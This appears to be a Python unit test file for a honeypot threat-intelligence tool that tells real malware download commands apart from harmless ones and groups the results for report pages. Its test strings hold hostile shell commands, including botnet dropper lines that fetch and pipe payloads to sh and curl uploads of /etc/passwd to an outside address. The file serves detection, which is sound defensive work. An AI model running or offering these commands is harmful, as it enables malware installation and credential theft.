"""Stage 93: what is not a download never becomes a malware URL. A plain command that only looks,
reports back or asks for its own address, a name the shell never filled in and an address with no
file are refused when a request is read, and rows stored before the rules are left out by readers."""
import unittest

from uninvited import droppers, urlfeed
from uninvited.droppers import extract

H = "93.184.7.9"          # a public address; nothing here is contacted


def urls(text):
    return [d.url for d in extract(text)]


class NotADownloadTests(unittest.TestCase):
    def test_address_echo_services_are_never_downloads(self):
        for cmd in ("curl -s http://ipinfo.io/ip", "wget -qO- http://api.ipify.org", "curl ifconfig.me",
                    "curl -s https://ipv4.icanhazip.com/", "wget -qO- http://checkip.amazonaws.com/x",
                    "curl http://ip-api.com/json", "curl -s https://httpbin.org/get"):
            self.assertEqual(urls(cmd), [], cmd)

    def test_a_look_or_an_upload_is_not_a_download(self):
        for cmd in (f"curl -I http://{H}/x.sh", f"curl -sI http://{H}/x.sh", f"curl --head http://{H}/x.sh",
                    f"wget --spider http://{H}/a.sh", f"curl -X POST http://{H}/r", f"curl -XPOST http://{H}/r",
                    f"curl -d a=1 http://{H}/r", f"curl -k --data-binary @f https://{H}/r",
                    f"curl -F f=@/etc/passwd http://{H}/u", f"curl -T /etc/passwd http://{H}/u",
                    f"wget --post-data=x http://{H}/r"):
            self.assertEqual(urls(cmd), [], cmd)

    def test_names_the_shell_never_filled_in_are_refused(self):
        for cmd in ("wget http://phubotnet.duckdns.org/$b", f"wget http://{H}/bins/${{ARCH}}",
                    f"tftp -g -r $b {H}", f"curl http://{H}/x.`uname -m`"):
            self.assertEqual(urls(cmd), [], cmd)

    def test_an_address_with_no_file_is_a_reachability_check(self):
        for cmd in (f"curl -s http://{H}/", f"curl http://{H}:8080", f"wget http://{H}"):
            self.assertEqual(urls(cmd), [], cmd)

    def test_real_droppers_are_still_kept(self):
        cases = {
            f"cd /tmp; wget http://{H}/bins/x86; chmod +x x86": f"http://{H}/bins/x86",
            f"curl -fsSL http://{H}/i.sh | sh": f"http://{H}/i.sh",
            f"curl -o/tmp/a http://{H}/a": f"http://{H}/a",
            f"curl -sSLo /tmp/a http://{H}/a": f"http://{H}/a",
            f"wget -T 10 http://{H}/a.sh": f"http://{H}/a.sh",
            f"wget -O- http://{H}/sh|sh": f"http://{H}/sh",
            f"curl -sH 'X-Id: 1' http://{H}/a.sh": f"http://{H}/a.sh",
            "busybox wget http://103.153.68.126/wget.sh": "http://103.153.68.126/wget.sh",
            f"curl http://{H}/bins/inst.sh?i=4": f"http://{H}/bins/inst.sh?i=4",
            f"tftp -g -r mips {H}": f"tftp://{H}/mips",
        }
        for cmd, want in cases.items():
            self.assertEqual(urls(cmd), [want], cmd)

    def test_stored_rows_are_judged_again(self):
        for url in ("http://phubotnet.duckdns.org/$b", "https://ipinfo.io/json", f"http://{H}/",
                    f"http://{H}:8080"):
            self.assertTrue(droppers.not_a_download(url), url)
            self.assertFalse(urlfeed.shown_ok(url, "", None), url)
        self.assertFalse(droppers.not_a_download(f"http://{H}/bins/x86"))
        self.assertTrue(urlfeed.shown_ok(f"http://{H}/bins/x86", H, None))


def row(url, host, hits=1, hosts=1, last=100, file="inst.sh", senders=("93.184.1.1",)):
    return {"url": url, "host": host, "hits": hits, "hosts": hosts, "first_ts": last - 10, "last_ts": last,
            "self_hosted": False, "confidence": 50, "via": [], "senders": list(senders), "tool": "",
            "file": file, "family": ""}


class PageTests(unittest.TestCase):
    def test_query_variants_are_one_row(self):
        from uninvited import pages_malware as pm
        rows = [row(f"hxxp://93[.]184[.]7[.]9/bins/inst[.]sh?i={i}", H, hits=2, last=200 - i,
                    senders=(f"93.184.1.{i}",)) for i in range(2, 9)]
        rows.append(row("hxxp://93[.]184[.]7[.]9/x86", H, file="x86", last=50))
        out = pm._group_variants(rows)
        self.assertEqual(len(out), 2)
        self.assertEqual(out[0]["url"], "hxxp://93[.]184[.]7[.]9/bins/inst[.]sh")
        self.assertEqual(out[0]["variants"], 7)
        self.assertEqual(out[0]["hits"], 14)
        self.assertEqual(len(out[0]["senders"]), 7)
        self.assertEqual(out[0]["last_ts"], 198)
        self.assertIn("7 different query strings", pm._url_cell({**out[0], "senders": []}, True))
        self.assertNotIn("query strings", pm._url_cell({**out[1], "senders": []}, True))

    def test_served_from_groups_by_host_most_files_first(self):
        from uninvited import pages_malware as pm
        rows = [row(f"hxxp://103[.]153[.]68[.]126/{n}", "103.153.68.126", file=n, senders=(f"93.184.2.{i}",))
                for i, n in enumerate(("wget.sh", "curl.sh", "tftp.sh", "ftpget.sh", "x.sh"))]
        rows.append(row("hxxp://93[.]184[.]7[.]9/m", H, file="m"))
        out = pm._servers(rows, None)
        self.assertEqual(out[0]["host"], "103[.]153[.]68[.]126")
        self.assertEqual((out[0]["urls"], out[0]["senders"], out[0]["more_files"]), (5, 5, 1))
        self.assertNotIn("103.153.68.126", pm._servers_panel({"servers": out, "now": 200, "words": "7 days"}))


if __name__ == "__main__":
    unittest.main()
